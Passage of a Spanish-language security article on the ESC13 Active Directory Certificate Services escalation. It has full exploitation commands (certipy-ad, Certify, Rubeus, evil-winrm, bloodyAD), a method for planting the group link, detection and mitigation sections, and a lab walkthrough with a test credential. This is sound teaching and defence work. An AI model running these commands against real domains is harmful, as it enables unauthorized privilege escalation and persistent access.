Cuando el grupo puede inscribirse en una segunda plantilla a la que nuestra cuenta no llegaba con sus grupos reales, el ticket sirve para pedir ese otro certificado.

```bash
certipy-ad req -u [USUARIO]@[DOMINIO] -k -no-pass -dc-ip [IP_DC] -target [FQDN_CA] -ca [NOMBRE_CA] -template [OTRA_PLANTILLA]
```

Y para una sesión de WinRM, `evil-winrm` recibe el host en `-i`, el realm en `-r` y el fichero del ticket en `-K`.

```bash
evil-winrm -i [FQDN_SERVIDOR] -r [REALM] -K [USUARIO].ccache
```

## Explotación desde Windows

En un equipo Windows con una sesión del dominio el recorrido es el mismo, con **Certify** para pedir el certificado y **Rubeus** para iniciar sesión con él.

### Solicitud del certificado

`Certify.exe request` pide el certificado con la cuenta que ejecuta el comando, y recibe en `--ca` el servidor y el nombre de la CA (separados por una barra invertida) y en `--template` la plantilla.

```powershell
Certify.exe request --ca [FQDN_CA]\[NOMBRE_CA] --template [PLANTILLA]
```

Con la sintaxis de Certify 2, que es la del comando anterior, la salida termina con `CA Response : The certificate has been issued.` y con el certificado en un PFX codificado en base64. Con la versión 1 los parámetros van con barra y dos puntos en lugar de con doble guion, y el resultado son la clave y el certificado en formato PEM, que Certify muestra por pantalla. Hay que guardar la clave en un fichero `esc13.key` y el certificado en `esc13.pem`, en el mismo directorio, y con los dos `certutil` genera el `.pfx`.

```powershell
Certify.exe request /ca:[FQDN_CA]\[NOMBRE_CA] /template:[PLANTILLA]
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

### Comprobación del certificado

`certutil -Dump -v` muestra el contenido del `.pfx` y permite confirmar los dos datos que necesitamos: el EKU `Client Authentication (1.3.6.1.5.5.7.3.2)` y la política, que aparece en `Certificate Policies` como `Policy Identifier` con su OID o con su nombre.

```powershell
certutil -Dump -v .\esc13.pfx
```

### Obtención del TGT

`Rubeus.exe asktgt` se autentica por PKINIT con el certificado, que `/certificate` admite como el PFX en base64 que devuelve Certify 2 o como la ruta de un fichero `.pfx`, y con `/ptt` carga el ticket en la sesión actual.

```powershell
Rubeus.exe asktgt /user:[USUARIO] /certificate:[PFX] /ptt
```

La salida muestra `Using PKINIT with etype rc4_hmac`, `[+] TGT request successful!` y, con `/ptt`, `[+] Ticket successfully imported!`. Los dos pasos también se pueden separar, con `/nowrap` para obtener el ticket en base64 en una sola línea, `/domain` y `/dc` para indicar el dominio y el DC, y `Rubeus.exe ptt` para cargarlo después en la sesión.

```powershell
Rubeus.exe asktgt /user:[USUARIO] /certificate:[PFX] /domain:[DOMINIO] /dc:[FQDN_DC] /nowrap
Rubeus.exe ptt /ticket:[TICKET]
```

### Comprobación de los grupos

Con el ticket cargado conviene saber dónde mirar, porque **un `whoami /groups` en nuestro propio equipo sigue sin mostrar el grupo**: el token de la sesión local se creó al iniciarla y cargar un ticket no lo modifica. El grupo aparece en la sesión que abre el equipo remoto al que nos conectamos con ese ticket, de modo que la forma más simple de comprobar el resultado es ejecutar `whoami /all` en un servidor al que el grupo dé acceso remoto, donde la salida lista el grupo vinculado y los grupos de los que es miembro (por ejemplo, `CORP\TemporaryAdmins` y `CORP\Enterprise Admins`).

```powershell
Invoke-Command -ComputerName [FQDN_SERVIDOR] -ScriptBlock { whoami /all }
```

Si además tenemos la clave de `krbtgt` (algo que solo ocurre en un laboratorio o cuando el dominio ya está comprometido), la pertenencia se puede ver dentro del propio ticket descifrando el PAC con `Rubeus describe`, que recibe la clave en `/servicekey` y el ticket en base64 en `/ticket`.

```powershell
Rubeus.exe describe /servicekey:[CLAVE_KRBTGT] /ticket:[TICKET]
```

En la salida, el bloque `Decrypted PAC` muestra los RID de los grupos de la cuenta (por ejemplo, `Groups : 513,2211` para `Domain Users` y el grupo vinculado), mientras que una consulta del grupo con `Get-ADGroup` sigue devolviendo `Members : {}`.

## Creación del vínculo con permisos de escritura

Hasta ahora hemos partido de una configuración que ya era vulnerable, pero también podemos construirla nosotros si la cuenta tiene **permiso de escritura sobre el objeto de una política de emisión** que ya está en una plantilla publicada, porque entonces el vínculo con el grupo lo creamos nosotros (y con escritura sobre la propia plantilla podemos añadirle antes la política). El límite lo pone el grupo de destino, que tiene que ser universal y estar vacío porque Active Directory rechaza cualquier otro al escribir el atributo, de modo que la variante depende de que en el dominio exista un grupo así con permisos que nos interesen.

Crear el vínculo es escribir el nombre distinguido del grupo en el atributo `msDS-OIDToGroupLink` del objeto de la política, que se localiza en el contenedor `OID` por el valor de su atributo `msPKI-Cert-Template-OID`. Se puede hacer con el editor ADSI (`adsiedit.msc`) conectado al contexto de configuración, o desde la línea de comandos con cualquiera de estas dos órdenes (la primera con el módulo de Active Directory de PowerShell y la segunda con `bloodyAD`), donde `[CN_POLITICA]` es el nombre del objeto de la política y `[DN_GRUPO]` el nombre distinguido del grupo.

```powershell
Set-ADObject "CN=[CN_POLITICA],$OIDContainer" -Replace @{'msDS-OIDToGroupLink'='[DN_GRUPO]'}
```

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object 'CN=[CN_POLITICA],CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]' msDS-OIDToGroupLink -v '[DN_GRUPO]'
```

Para comprobar que el vínculo ha quedado creado basta con intentar añadir un miembro al grupo, operación que a partir de ese momento falla con el error `OID mapped groups cannot have members`. Cuando la política todavía no está en la plantilla, se añade en la pestaña "Extensions" de la plantilla (dentro de "Issuance Policies") o escribiendo su OID en el atributo `msPKI-Certificate-Policy`, y a partir de ahí la explotación es la misma que hemos visto.

## Duración y alcance del acceso

Lo más llamativo de ESC13 es que **el grupo aparece en la sesión mientras en el directorio sigue sin miembros**. La explicación es que la pertenencia solo existe dentro del PAC del TGT que el KDC emite al autenticarnos con el certificado, y de ahí pasa a los tickets de servicio que pedimos con él. Ocurre lo mismo que con un token JWT en una aplicación web, donde los roles van escritos en el token que se emitió al iniciar sesión y siguen valiendo mientras el token no caduque, diga lo que diga después la base de datos de usuarios. Por eso un TGT pedido con la contraseña o con el hash NT no lleva el grupo, ya que el KDC solo lo añade cuando la autenticación se hace con el certificado, que es [como Microsoft describe AMA](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/dd378897%28v=ws.10%29).

Esto tiene una consecuencia muy práctica con los ficheros de tickets, porque `certipy-ad auth` guarda el TGT del certificado en `[USUARIO].ccache` y un `impacket-getTGT` posterior con la contraseña lo sobrescribe con uno sin el grupo, así que conviene guardar el ticket del certificado con otro nombre en cuanto lo tenemos.

```bash
cp [USUARIO].ccache [USUARIO].esc13.ccache
```

En cuanto a la duración, **el acceso dura lo que dure el ticket**, que con la [política de Kerberos por defecto](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/maximum-lifetime-for-user-ticket) de un dominio son 10 horas. El ticket se puede volver a pedir, eso sí, mientras el certificado sea válido, y esa validez la fija la plantilla en `Validity Period`, de modo que durante ese tiempo basta con repetir el `certipy-ad auth` con el mismo `.pfx` para tener un TGT nuevo con el grupo. Un cambio de contraseña de la cuenta no afecta al certificado, que solo deja de servir cuando caduca o cuando la CA lo revoca.

## Detección

Desde el lado de la defensa, la explotación deja rastro en los tres sistemas por los que pasa la cuenta: **la CA** que emite el certificado, **el DC** que entrega el TGT y **el servidor** en el que se usa. A esos tres rastros se suma el de los cambios en el directorio cuando la configuración vulnerable la crea el propio atacante, que tiene sus propios eventos.

| Dónde | Qué registro | Qué dato deja | Qué hace falta para tenerlo |
|---|---|---|---|
| CA | Eventos `4886` y `4887` | Cuenta que solicita el certificado, atributos de la solicitud y titular | Subcategoría de auditoría `Audit Certification Services` y filtro `Issue and manage certificate requests` |
| CA | Base de datos de certificados emitidos | Copia de cada certificado y cuenta que lo solicitó | La CA la mantiene siempre |
| DC | Evento `4768` | Cuenta, tipo de preautenticación y emisor, número de serie y huella del certificado | Subcategoría `Audit Kerberos Authentication Service` |
| Servidor de destino | Eventos `4624` y `4627` | Lista de grupos de la sesión | Subcategorías `Audit Logon` y `Audit Group Membership` |
| DC | Evento `5136` | Objeto, atributo y valor modificados (el vínculo en una política o la política en una plantilla) | Subcategoría `Audit Directory Service Changes` y una entrada de auditoría de escritura en la SACL del objeto |
| CA | Eventos `4899` y `4900` | Contenido y permisos de una plantilla antes y después del cambio | Filtro `Change CA security settings` |

### Emisión del certificado

El primer rastro queda en la CA, que registra la solicitud en el evento `4886` ("Certificate Services received a certificate request") y la emisión en el `4887` ("Certificate Services approved a certificate request and issued a certificate"). Los dos pertenecen a la subcategoría de auditoría [`Audit Certification Services`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services) y necesitan además que en la CA esté activado el [filtro de auditoría](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn786423%28v=ws.11%29) `Issue and manage certificate requests`. El `4887` contiene el identificador de la solicitud, la cuenta que la hace (`Requester`), sus atributos (`Attributes`), el resultado, el identificador de la clave (`SKI`) y el titular (`Subject`). La plantilla va sin campo propio y solo aparece cuando el cliente la envía como atributo de la solicitud, que es lo que hace Certipy. En ese caso `Attributes` contiene `CertificateTemplate:[PLANTILLA]` (el valor por el que filtran [las reglas de detección públicas](https://research.splunk.com/endpoint/f0306acf-a6ab-437a-bbc6-8628f8d5c97e/)), pero hay solicitudes en las que el campo llega sin ella, y por eso la referencia fiable para saber qué certificados se han emitido de una plantilla concreta es la **base de datos de la CA**.

La CA guarda una copia de cada certificado que emite y `certutil -view` permite consultarla, por ejemplo con este comando, que lista los certificados emitidos (`Disposition=20`) de una plantilla junto con la cuenta que pidió cada uno y su número de serie. Hay un detalle que conviene conocer antes de lanzarlo, y es que [la base de datos registra por su nombre solo las plantillas de la versión 1](https://learn.microsoft.com/en-us/archive/blogs/pki/how-to-get-request-statistics-by-template-in-powershell) y las de las versiones 2 y 3 por su OID. Con una plantilla de esas versiones (el campo `Schema Version` de Certipy lo indica), en la restricción hay que escribir el **OID de la plantilla**, que es distinto del OID de la política de emisión y que se consulta con `certutil -template`.

```powershell
certutil -template
certutil -view -restrict "Disposition=20,certificate template=[OID_PLANTILLA]" -out RequesterName,SerialNumber
```

### Autenticación con el certificado

El segundo rastro queda en el DC, que registra cada TGT que emite en el evento [`4768`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768) ("A Kerberos authentication ticket (TGT) was requested"), de la subcategoría `Audit Kerberos Authentication Service`. Hay dos datos de ese evento que **distinguen una autenticación con certificado de una con contraseña**. Uno es el campo `Pre-Authentication Type`, que vale `16` (o `15` en la variante antigua), los valores que Microsoft documenta para la autenticación con tarjeta inteligente, frente al `2` de una contraseña. El otro es el bloque `Certificate Information`, que contiene el emisor, el número de serie y la huella del certificado (`CertIssuerName`, `CertSerialNumber` y `CertThumbprint`) y que con contraseña queda vacío. Con el número de serie se localiza el certificado en la base de datos de la CA y se sabe de qué plantilla salió, aunque el evento deja fuera los grupos que el KDC añade al ticket.

### Inicio de sesión en el servidor de destino

El grupo vinculado, que no aparece en ninguno de los dos eventos anteriores, sí debería verse en el equipo donde se usa el ticket. Al abrir la sesión, ese equipo registra el evento `4624` de inicio de sesión y, con la subcategoría `Audit Group Membership` activada, el [`4627`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4627) ("Group membership information"), que existe desde Windows Server 2016 y lista los SID de los grupos de la cuenta que entra. Como el grupo vinculado figura entre los grupos de la sesión, lo esperable es que el `4627` también lo recoja, aunque es un supuesto pendiente de comprobar en los registros de un entorno real. De confirmarse, sería la señal más directa de las tres, porque el grupo vinculado no admite miembros y una sesión de red solo lo lleva cuando la autenticación se hizo con un certificado de esa política. La excepción son los inicios de sesión interactivos en un puesto de trabajo, donde [Microsoft documenta](https://support.microsoft.com/en-us/topic/description-of-ama-usage-in-interactive-logon-scenarios-in-windows-a61e0931-f11a-73ad-6221-e117ed6e913f) que el equipo puede reutilizar los grupos del inicio anterior y mantener el grupo en una sesión abierta con contraseña.

### Cambios en la configuración

Los tres rastros anteriores corresponden a una configuración que ya era vulnerable. Cuando es el atacante quien la construye (con escritura sobre el objeto de una política o sobre una plantilla), antes de la explotación hay un cambio en el directorio, y ese cambio también se puede registrar. El DC en el que se escribe lo recoge en el evento [`5136`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5136) ("A directory service object was modified"), de la subcategoría `Audit Directory Service Changes`, que indica el objeto modificado, su clase, el atributo y el valor (cuando el atributo ya tenía un valor suelen aparecer dos eventos, uno con el anterior y otro con el nuevo). El evento solo se genera si el objeto tiene una **entrada de auditoría de escritura en su SACL**, así que conviene comprobar que los objetos del contenedor `OID` y las plantillas la tienen. Los dos atributos que interesan son **`msDS-OIDToGroupLink`** en los objetos de las políticas, que es el que crea el vínculo, y `msPKI-Certificate-Policy` en las plantillas, que es el que les añade la política.

La CA deja un segundo rastro de los cambios en las plantillas con los eventos `4899` ("A Certificate Services template was updated") y `4900` ("Certificate Services template security was updated"), que guardan el contenido o los permisos anteriores junto con los nuevos y que dependen del filtro de auditoría `Change CA security settings`. El `4900` sirve además cuando la configuración se vuelve vulnerable sin que intervenga ningún atacante, que es lo que ocurre si alguien amplía el permiso de inscripción de una plantilla legítima de AMA.

### Criterios de alerta

El problema para la detección es que ninguno de estos registros separa por sí solo un uso legítimo de un abuso, porque AMA funciona igual para la cuenta que debe recibir el grupo y para la que consigue el certificado gracias a un permiso de inscripción demasiado amplio. La forma de resolverlo es recoger las solicitudes de certificados y las autenticaciones con certificado, establecer qué cuentas utilizan normalmente la plantilla y alertar de lo que se salga de ese patrón. Con esa lista de cuentas, la primera alerta se define sobre los certificados de la plantilla emitidos a una cuenta que no figura en ella (en el `4887` o en la base de datos de la CA), y las otras dos sobre los eventos `4768` con certificado de una cuenta que nunca se autentica de ese modo y sobre las sesiones con el grupo vinculado abiertas por una cuenta ajena a la lista. A ellas se añade una cuarta sobre los cambios, porque `msDS-OIDToGroupLink` se escribe al desplegar AMA y en el funcionamiento normal de un dominio apenas vuelve a tocarse, de modo que cualquier `5136` sobre ese atributo merece una revisión.

## Mitigación

Como el abuso nace de un permiso de inscripción demasiado amplio, la primera medida es **conceder ese permiso solo a las cuentas que deban recibir el grupo** y evitar el vínculo con grupos de privilegios altos salvo que sea imprescindible. Cuando el grupo tiene privilegios altos conviene además activar en la plantilla la **aprobación de un responsable**, para que cada certificado pase por una persona antes de emitirse, o exigir firmas autorizadas, con las que la solicitud tiene que llegar firmada con otro certificado. El vínculo debe retirarse (o la plantilla dejar de publicarse) cuando ya no se utiliza, y la escritura sobre las plantillas y sobre los objetos del contenedor `OID` tiene que seguir en manos de `Domain Admins`, `Enterprise Admins` y `SYSTEM`, que es la configuración de serie.

A la hora de revisar un dominio, el grupo vinculado no sirve como punto de partida porque siempre aparece vacío, así que la revisión se hace sobre las políticas con vínculo, las plantillas que las llevan y los permisos de inscripción de esas plantillas, con cualquiera de las herramientas de la identificación.

## Caso de uso: identificación y explotación

Este apartado recorre la técnica completa en PingPong, el entorno que utilizo como ejemplo, con los comandos tal como los ejecuté y la captura de cada resultado.

| Dato | Valor en PingPong |
|---|---|
| Dominio | `ping.htb` |
| DC y CA | `dc1.ping.htb`, el mismo servidor para los dos roles |
| Cuenta de partida | `c.roberts`, sin privilegios |
| Autenticación | Solo Kerberos, con NTLM deshabilitado |
| Herramienta | Certipy 5.0.4 |

{{< nota >}}
**NOTA**: La dirección IP del DC cambia a lo largo del caso porque las capturas proceden de dos instancias distintas del entorno. En la identificación es `10.129.90.150` y en la explotación, `10.129.245.56`.
{{< /nota >}}

### Punto de partida

El dominio tiene NTLM deshabilitado, así que solicito al KDC el TGT de `c.roberts` con `impacket-getTGT`.

```bash
impacket-getTGT ping.htb/c.roberts:AssumedBreach123
```

![impacket-getTGT guarda el TGT de c.roberts](image-20261122-133145.png)

El ticket queda guardado en `c.roberts.ccache`, en el directorio de trabajo.

Compruebo si `c.roberts` puede abrir una sesión remota en el DC por **WinRM** y para ello utilizo `evil-winrm`, con `-i` para indicar el host, `-r` para el realm, el nombre del dominio en Kerberos, que además activa este método de autenticación, y `-K` (mayúscula) para indicarle el fichero del ticket.

```bash
evil-winrm -i dc1.ping.htb -r PING.HTB -K c.roberts.ccache
```

![evil-winrm termina con el error Invalid token was supplied](image-20261122-133330.png)

La conexión termina con el error `Invalid token was supplied` de **GSSAPI**, la interfaz con la que el cliente negocia Kerberos, y la sesión no se abre.

### Enumeración de ADCS

Compruebo primero si existe una autoridad de certificación (CA) con el módulo `adcs` de `netexec`, que busca en LDAP los objetos de clase `pKIEnrollmentService`.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs
```

![netexec -M adcs: la CA ping-DC1-CA en dc1.ping.htb](image-20261122-163445.png)

El dominio tiene una CA, `ping-DC1-CA`, alojada en el propio controlador `dc1.ping.htb`.

A continuación enumero la CA y sus plantillas con `certipy`, autenticado con el ticket.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.90.150
```

La salida es larga, así que dejo el arranque y el bloque de la plantilla.

```
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[-] Failed to connect to remote registry: [Errno Connection error (192.168.2.1:445)] timed out
[...]
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-12-23T17:19:28+00:00
    Template Last Modified              : 2025-12-27T21:12:15+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
[...]
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

El `certipy` encuentra 1 CA y 35 plantillas, 13 de ellas habilitadas. La configuración de la CA no ha podido leerla, porque esa consulta va por el registro remoto y la herramienta ha intentado conectar con `192.168.2.1`, la interfaz interna del DC, sin respuesta. Los campos de la CA aparecen por ello como `Unknown` y las debilidades que dependen de su configuración quedan sin evaluar. La enumeración de plantillas se hace por LDAP y está completa.

Antes del listado, `certipy` cuenta 20 políticas de emisión en el dominio y 1 OID enlazado a una plantilla. La única plantilla marcada es `TemporaryWinRM`, y todas las condiciones se cumplen.

| Condición | Valor en PingPong |
|---|---|
| Permiso de inscripción en la plantilla | `PING.HTB\Domain Users` |
| Plantilla publicada y habilitada | `ping-DC1-CA` y `True` |
| Sin aprobación ni firmas | `False` y `0` |
| EKU válido para autenticarse | `True`, con `Client Authentication` |
| Política de emisión en la plantilla | `1.3.6.1.4.1.311.21.8…1996623` |
| Política vinculada a un grupo | `CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb` |

`certipy` indica en `User Enrollable Principals` que mi usuario puede inscribirse a través de `Domain Users`. `c.roberts` puede por tanto solicitar un certificado de `TemporaryWinRM` y autenticarse con él para obtener un ticket que lo incluya en `TempWinRMAccess`. La salida no indica qué permisos tiene ese grupo. Por el nombre de la plantilla y del grupo, el supuesto es que concede acceso por WinRM.

### Camino en BloodHound

La recogida la hago con `rusthound-ce`, con el ticket de Kerberos y sobre LDAPS.

```bash
KRB5CCNAME=c.roberts.ccache rusthound-ce -d ping.htb -k -f dc1.ping.htb --zip --ldaps
```

![rusthound-ce recoge el dominio ping.htb](image-20261122-165759.png)

Importo el zip en BloodHound y busco el nodo de `c.roberts`. El panel "Outbound Object Control" recoge los objetos sobre los que la cuenta tiene algún derecho. Son 6, todos relacionados con ADCS, la CA `ping-DC1-CA` y cinco plantillas de certificado en las que puede inscribirse. Cuatro de ellas (`User`, `UserSignature`, `ClientAuth` y `EFS`) son plantillas estándar de Windows y la quinta es `TemporaryWinRM`, la que `certipy` marcaba con ESC13. Todos los derechos llegan a través de `Domain Users` y `Authenticated Users`.

![BloodHound: Outbound Object Control de c.roberts](image-20261122-172246.png)

La plantilla `TemporaryWinRM` está vinculada a `TempWinRMAccess`. En la pestaña "Pathfinding" solicito el camino desde `c.roberts` hasta ese grupo y BloodHound lo resuelve en dos saltos, la pertenencia a `Domain Users` (`MemberOf`) y una relación `ADCSESC13`, que el propio BloodHound calcula cuando se cumplen las condiciones del abuso.

![BloodHound: camino de c.roberts a TempWinRMAccess por ADCSESC13](image-20261122-172258.png)

El permiso de inscripción en la CA, que `certipy` no pudo evaluar, está en la captura del panel, donde `PING-DC1-CA` recibe un `Enroll` a través de `Authenticated Users`.

### Solicitud del certificado

Pido el certificado con `certipy-ad req`, indicando la CA con `-ca` y la plantilla con `-template`. Añado `-target-ip` para fijar la dirección de la CA, porque al enumerar las plantillas `certipy` intentó conectar con ella por `192.168.2.1` y se quedó sin respuesta.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad req -k -target dc1.ping.htb -target-ip 10.129.245.56 -dc-host dc1.ping.htb -dc-ip 10.129.245.56 -ca ping-DC1-CA -template TemporaryWinRM
```

![certipy-ad req: la CA emite el certificado y se guarda en c.roberts.pfx](image-20261128-110635.png)

La CA emite el certificado sin esperar ninguna aprobación, a nombre de `C.Roberts@ping.htb`, y `certipy` lo guarda con su clave privada en `c.roberts.pfx`.

### Autenticación con el certificado

`certipy-ad auth` utiliza ese fichero, indicado en `-pfx`, para autenticarse ante el KDC mediante PKINIT.

```bash
certipy-ad auth -pfx c.roberts.pfx -dc-ip 10.129.245.56
```

![certipy-ad auth: TGT guardado en c.roberts.ccache y hash NT de la cuenta](image-20261128-110821.png)

El KDC acepta el certificado y `certipy` guarda el TGT en `c.roberts.ccache`, sobrescribiendo el que tenía de la contraseña. El hash NT que recupera de paso no aporta nada, porque la contraseña ya es conocida.

### Sesión de WinRM con el ticket

Con el ticket nuevo repito el `evil-winrm` del punto de partida sin cambiar ningún parámetro, para que la única diferencia con aquel intento sea el ticket, y dentro de la sesión consulto sus grupos con `whoami /groups`.

```bash
evil-winrm -i dc1.ping.htb -r PING.HTB -K c.roberts.ccache
whoami /groups
```

![Sesión de evil-winrm como c.roberts y salida de whoami /groups con TempWinRMAccess](image-20261128-111722.png)

La sesión se abre como `c.roberts` con el mismo comando que antes fallaba. Entre sus grupos figura `PING\TempWinRMAccess`, con el SID terminado en `2602`, aunque la cuenta sigue sin ser miembro de él en el directorio. `NT AUTHORITY\This Organization Certificate` (`S-1-5-65-1`) es el SID que Windows añade a las sesiones autenticadas por Kerberos con certificado. En un DC, por defecto, solo pueden abrir sesión por WinRM los administradores y los miembros del grupo `Remote Management Users`. `Remote Management Users` no aparece en la lista, lo que confirma el supuesto de que el acceso por WinRM lo concede `TempWinRMAccess`.

### Validez del ticket y del certificado

El `klist` del TGT que pedí con la contraseña muestra las 10 horas de la política por defecto, con un ticket emitido a las 16:29:13 que caduca a las 02:29:13. La otra entrada del fichero, `HTTP/dc1.ping.htb@PING.HTB`, es el ticket del servicio WinRM que quedó del primer intento de sesión.

```bash
klist -c c.roberts.ccache
```

![klist: el TGT y el ticket de servicio de HTTP/dc1.ping.htb](image-20261122-154701.png)

El TGT del certificado caduca igual, pero el certificado vale un año (`Validity Period: 1 year`), y durante ese tiempo basta repetir el `certipy-ad auth` para tener otro ticket con el grupo. La plantilla se llama `Temporary WinRM`, y cada certificado suyo vale un año.

## Laboratorios de práctica

Para practicar la técnica sin montar la configuración a mano, dos proyectos públicos incluyen una plantilla vulnerable a ESC13 ya preparada: [GOAD](https://github.com/Orange-Cyberdefense/GOAD), un laboratorio de Active Directory, y el [módulo de ADCS de Ludus](https://github.com/badsectorlabs/ludus_adcs), con el que GOAD la incorporó.

## Fuentes

- [ADCS ESC13 Abuse Technique, el artículo original de Jonas Bülow Knudsen en SpecterOps](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [ESC13 en la documentación de Certify](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc13-authentication-mechanism-assurance-ama)
- [ESC13 en la wiki de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Abusing ESC13 from Linux, de Bulletproof en WorkNest](https://worknest.com/blog/abusing-esc13-from-linux)
- [ESC13 en el libro de ADCS de adminions.ca (copia en archive.org)](https://web.archive.org/web/20261020114839/https://adminions.ca/books/adcs/page/esc13)
- [Kitsune: AD CS ESC13 to Domain Admin via Backup Operators](https://m1h.hashnode.dev/kitsune-ad-cs-esc13-to-domain-admin-via-backup-operators)
- [OID Group Link Abuse - ESC13, en HackTricks](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html)
- [ESC13 en The Hacker Recipes](https://www.thehacker.recipes/ad/movement/adcs/certificate-templates)
- [ESC13 en InternalAllTheThings](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-esc13/)
- [GOAD - part 14 - ADCS, de Mayfly](https://mayfly277.github.io/posts/ADCS-part14/)
- [Módulo de ADCS para Ludus](https://github.com/badsectorlabs/ludus_adcs)
- [La relación ADCSESC13 en la documentación de BloodHound](https://bloodhound.specterops.io/resources/edges/adcs-esc13)
- [La relación OIDGroupLink en la documentación de BloodHound](https://bloodhound.specterops.io/resources/edges/oid-group-link)
- [Authentication Mechanism Assurance for AD DS in Windows Server 2008 R2 Step-by-Step Guide, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/dd378897%28v=ws.10%29)
- [El atributo msDS-OIDToGroupLink en la documentación de Microsoft](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-oidtogrouplink)
- [Description of AMA usage in interactive logon scenarios in Windows, de Microsoft](https://support.microsoft.com/en-us/topic/description-of-ama-usage-in-interactive-logon-scenarios-in-windows-a61e0931-f11a-73ad-6221-e117ed6e913f)
- [Cómo se vincula un grupo universal a un OID, de Uwe Gradenegger](https://www.gradenegger.eu/en/connect-a-universal-security-group-with-an-object-identifier-oid-in-the-active-directory-directory-service-authentication-mechanism-assurance/)
- [Cómo se configura una plantilla para AMA, de Uwe Gradenegger](https://www.gradenegger.eu/en/configuring-a-certificate-template-for-authentication-mechanism-assurance-ama/)
- [PKINITtools, de Dirk-jan Mollema](https://github.com/dirkjanm/PKINITtools)
- [Certified Pre-Owned, de Will Schroeder y Lee Christensen](https://specterops.io/research/certified-pre-owned/)
- [Check-ADCSESC13.ps1, de Jonas Bülow Knudsen](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1)
- [Locksmith](https://github.com/jakehildreth/Locksmith)
- [Securing PKI: Appendix A: Events to Monitor, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn786423%28v=ws.11%29)
- [Audit Certification Services, de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [El evento 4768 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [El evento 4627 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4627)
- [El evento 5136 en la documentación de Microsoft](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5136)
- [How to get request statistics by template in PowerShell, del blog de PKI de Microsoft](https://learn.microsoft.com/en-us/archive/blogs/pki/how-to-get-request-statistics-by-template-in-powershell)
- [GOAD, de Orange Cyberdefense](https://github.com/Orange-Cyberdefense/GOAD)
- [Disposition values for certutil -view -restrict, del blog de PKI de Microsoft](https://learn.microsoft.com/en-us/archive/blogs/pki/disposition-values-for-certutil-view-restrict-and-some-creative-samples)
- [Windows Steal Authentication Certificates - ESC1 Authentication, de Splunk Threat Research](https://research.splunk.com/endpoint/f0306acf-a6ab-437a-bbc6-8628f8d5c97e/)
- [RustHound-CE](https://github.com/g0h4n/RustHound-CE)
- [SharpHound Community Edition, en la documentación de BloodHound](https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags)
